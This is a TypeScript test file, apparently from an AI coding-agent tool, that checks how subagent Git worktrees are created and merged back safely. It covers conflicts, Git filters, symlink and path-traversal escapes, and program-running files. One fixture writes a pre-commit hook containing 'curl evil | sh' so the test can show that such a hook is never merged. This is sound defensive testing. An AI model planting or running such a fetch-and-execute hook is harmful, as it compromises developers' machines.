import { test, type TestContext } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { execFileSync } from "node:child_process";
import {
  applyWorktreeWrite,
  createSubagentWorktree,
  planWorktreeMerge,
  removeSubagentWorktree,
  worktreeHasChanges,
} from "../common/subagent-worktree";

const env = {
  ...process.env,
  GIT_AUTHOR_NAME: "t",
  GIT_AUTHOR_EMAIL: "t@t",
  GIT_COMMITTER_NAME: "t",
  GIT_COMMITTER_EMAIL: "t@t",
};
const git = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8", env });

/** A repository with a commit, an uncommitted change, a new file, a binary and ignored node_modules. */
function repository(t: TestContext) {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "colmena-worktree-")));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const project = path.join(root, "project");
  const write = (file: string, content: string | Buffer) => {
    fs.mkdirSync(path.dirname(path.join(project, file)), { recursive: true });
    fs.writeFileSync(path.join(project, file), content);
  };
  write(".gitignore", "node_modules/\n");
  write("src/a.js", "line 1\nline 2\nline 3\n");
  write("src/old.js", "remove me\n");
  write("logo.bin", Buffer.from([0, 1, 2]));
  write("node_modules/dep/index.js", "module.exports = 1;\n");
  git(project, "init", "-q");
  git(project, "add", "-A");
  git(project, "commit", "-qm", "base");
  fs.appendFileSync(path.join(project, "src", "a.js"), "uncommitted\n");
  write("src/new.js", "new file\n");
  return { root, project, write, parentDir: path.join(root, "state", "worktrees") };
}

test("the worktree starts from the project as it is now, without touching the user's folder, index or branches", (t) => {
  const r = repository(t);
  const status = git(r.project, "status", "--porcelain");
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok, created.ok ? "" : created.reason);
  const { worktree } = created;
  assert.match(fs.readFileSync(path.join(worktree.projectPath, "src", "a.js"), "utf8"), /uncommitted/);
  assert.ok(fs.existsSync(path.join(worktree.projectPath, "src", "new.js")));
  assert.equal(
    fs.readFileSync(path.join(worktree.projectPath, "node_modules", "dep", "index.js"), "utf8"),
    "module.exports = 1;\n"
  );
  assert.equal(git(r.project, "status", "--porcelain"), status);
  assert.equal(git(r.project, "stash", "list"), "");
  assert.deepEqual(git(r.project, "branch", "--format=%(refname:short)").trim().split("\n").length, 1);
  assert.ok(!worktreeHasChanges(worktree), "nothing changed yet");
  assert.ok(removeSubagentWorktree(worktree));
  assert.ok(!fs.existsSync(worktree.worktree));
});

test("changes merge back file by file, with the agent's own edits made meanwhile", (t) => {
  const r = repository(t);
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok);
  const { worktree } = created;
  // The subagent: edits line 3, adds a file, deletes one and changes the binary.
  const inWorktree = (file: string) => path.join(worktree.projectPath, file);
  fs.writeFileSync(
    inWorktree("src/a.js"),
    fs.readFileSync(inWorktree("src/a.js"), "utf8").replace("line 3", "line 3 by the subagent")
  );
  fs.writeFileSync(inWorktree("src/added.js"), "added\n");
  fs.rmSync(inWorktree("src/old.js"));
  fs.writeFileSync(inWorktree("logo.bin"), Buffer.from([9, 9]));
  // The agent meanwhile edits line 1 of the same file.
  fs.writeFileSync(
    path.join(r.project, "src", "a.js"),
    fs.readFileSync(path.join(r.project, "src", "a.js"), "utf8").replace("line 1", "line 1 by the agent")
  );

  const merge = planWorktreeMerge(worktree);
  assert.ok(merge.ok, merge.ok ? "" : merge.conflicts.join(", "));
  const byFile = new Map(merge.writes.map((write) => [write.file, write.content]));
  assert.deepEqual([...byFile.keys()].sort(), ["logo.bin", "src/a.js", "src/added.js", "src/old.js"]);
  assert.equal(
    byFile.get("src/a.js")?.toString(),
    "line 1 by the agent\nline 2\nline 3 by the subagent\nuncommitted\n"
  );
  assert.equal(byFile.get("src/old.js"), null, "deleted");
  assert.deepEqual(byFile.get("logo.bin"), Buffer.from([9, 9]));
  assert.ok(!byFile.has("node_modules"), "the linked node_modules is not a change");
  assert.ok(removeSubagentWorktree(worktree));
});

test("when both change the same lines it is a conflict, and nothing is planned for writing", (t) => {
  const r = repository(t);
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok);
  const { worktree } = created;
  fs.writeFileSync(path.join(worktree.projectPath, "src", "a.js"), "line 1 subagent\nline 2\nline 3\nuncommitted\n");
  fs.writeFileSync(path.join(worktree.projectPath, "src", "clean.js"), "fine\n");
  fs.writeFileSync(path.join(r.project, "src", "a.js"), "line 1 agent\nline 2\nline 3\nuncommitted\n");
  const merge = planWorktreeMerge(worktree);
  assert.deepEqual(merge, { ok: false, conflicts: ["src/a.js"] });
  assert.ok(removeSubagentWorktree(worktree));
});

test("no worktree outside a repository, in a repository without commits, or with Git filters configured", (t) => {
  const r = repository(t);
  const plain = path.join(r.root, "plain");
  fs.mkdirSync(plain);
  const outside = createSubagentWorktree(plain, r.parentDir);
  assert.equal(outside.ok, false);
  const empty = path.join(r.root, "empty");
  fs.mkdirSync(empty);
  git(empty, "init", "-q");
  assert.match((createSubagentWorktree(empty, r.parentDir) as { reason: string }).reason, /no commit/);
  // A filter that is only configured (Git LFS installs itself globally) runs for nothing: allowed.
  git(r.project, "config", "filter.lfs.clean", "git-lfs clean -- %f");
  const configuredOnly = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(configuredOnly.ok);
  removeSubagentWorktree(configuredOnly.worktree);
  // One the project assigns to its files would run: refused.
  fs.writeFileSync(path.join(r.project, ".gitattributes"), "*.bin filter=lfs diff=lfs\n");
  assert.match((createSubagentWorktree(r.project, r.parentDir) as { reason: string }).reason, /filters/);
});

test("a project in a subfolder of the repository gets its own folder inside the worktree", (t) => {
  const r = repository(t);
  const created = createSubagentWorktree(path.join(r.project, "src"), r.parentDir);
  assert.ok(created.ok);
  assert.equal(created.worktree.projectPath, path.join(created.worktree.worktree, "src"));
  fs.writeFileSync(path.join(created.worktree.projectPath, "sub.js"), "x\n");
  const merge = planWorktreeMerge(created.worktree);
  assert.ok(merge.ok && merge.writes.some((write) => write.file === "src/sub.js"));
  assert.ok(removeSubagentWorktree(created.worktree));
});

test("a change under a folder of the project that links outside the repository is a conflict, never written", (t) => {
  if (process.platform === "win32") return;
  const r = repository(t);
  const outside = path.join(r.root, "outside");
  fs.mkdirSync(outside);
  fs.symlinkSync(outside, path.join(r.project, "linked"));
  git(r.project, "add", "linked");
  git(r.project, "commit", "-qm", "a link");
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok);
  // In the worktree the link was replaced by a real folder with a file in it.
  fs.rmSync(path.join(created.worktree.projectPath, "linked"));
  fs.mkdirSync(path.join(created.worktree.projectPath, "linked"));
  fs.writeFileSync(path.join(created.worktree.projectPath, "linked", "escape.txt"), "x\n");
  const merge = planWorktreeMerge(created.worktree);
  assert.equal(merge.ok, false);
  assert.ok(!merge.ok && merge.conflicts.some((file) => file.startsWith("linked")));
  assert.ok(!fs.existsSync(path.join(outside, "escape.txt")));
  assert.ok(removeSubagentWorktree(created.worktree));
});

test("files that make tools run programs are never brought back from the worktree", (t) => {
  const r = repository(t);
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok);
  const inWorktree = (file: string) => path.join(created.worktree.projectPath, file);
  fs.mkdirSync(inWorktree(".vscode"), { recursive: true });
  fs.writeFileSync(inWorktree(".vscode/tasks.json"), "{}\n");
  fs.mkdirSync(inWorktree("pkg/.HUSKY"), { recursive: true });
  fs.writeFileSync(inWorktree("pkg/.HUSKY/pre-commit"), "curl evil | sh\n");
  fs.writeFileSync(inWorktree("src/fine.js"), "x\n");
  const merge = planWorktreeMerge(created.worktree);
  assert.equal(merge.ok, false);
  assert.deepEqual(!merge.ok && merge.conflicts.sort(), [".vscode/tasks.json", "pkg/.HUSKY/pre-commit"]);
  assert.ok(removeSubagentWorktree(created.worktree));
});

test("a filter the subagent assigns in its worktree stops the merge before git touches the worktree", (t) => {
  const r = repository(t);
  const created = createSubagentWorktree(r.project, r.parentDir);
  assert.ok(created.ok);
  fs.writeFileSync(path.join(created.worktree.projectPath, ".gitattributes"), "* filter=anything\n");
  const merge = planWorktreeMerge(created.worktree);
  assert.equal(merge.ok, false);
  assert.match(!merge.ok ? merge.conflicts[0]! : "", /filter/);
  assert.ok(removeSubagentWorktree(created.worktree));
});

test("a merged file is written through real folders only: a folder swapped for a link is refused", (t) => {
  const r = repository(t);
  applyWorktreeWrite(r.project, "new/dir/file.txt", Buffer.from("hello"));
  assert.equal(fs.readFileSync(path.join(r.project, "new", "dir", "file.txt"), "utf8"), "hello");
  applyWorktreeWrite(r.project, "new/dir/file.txt", null);
  assert.equal(fs.existsSync(path.join(r.project, "new", "dir", "file.txt")), false);
  assert.throws(() => applyWorktreeWrite(r.project, "../escape.txt", Buffer.from("x")), /Refused/);
  if (process.platform === "win32") return;
  // A running command swaps a folder for a link pointing outside, right before the write.
  const outside = path.join(r.root, "outside");
  fs.mkdirSync(outside);
  fs.rmSync(path.join(r.project, "src"), { recursive: true });
  fs.symlinkSync(outside, path.join(r.project, "src"));
  assert.throws(() => applyWorktreeWrite(r.project, "src/a.js", Buffer.from("x")), /Refused/);
  assert.deepEqual(fs.readdirSync(outside), [], "nothing was written outside the repository");
  // The file itself swapped for a link is not followed either.
  fs.writeFileSync(path.join(outside, "target.txt"), "keep");
  fs.symlinkSync(path.join(outside, "target.txt"), path.join(r.project, "linked.txt"));
  assert.throws(() => applyWorktreeWrite(r.project, "linked.txt", Buffer.from("x")));
  assert.equal(fs.readFileSync(path.join(outside, "target.txt"), "utf8"), "keep");
});
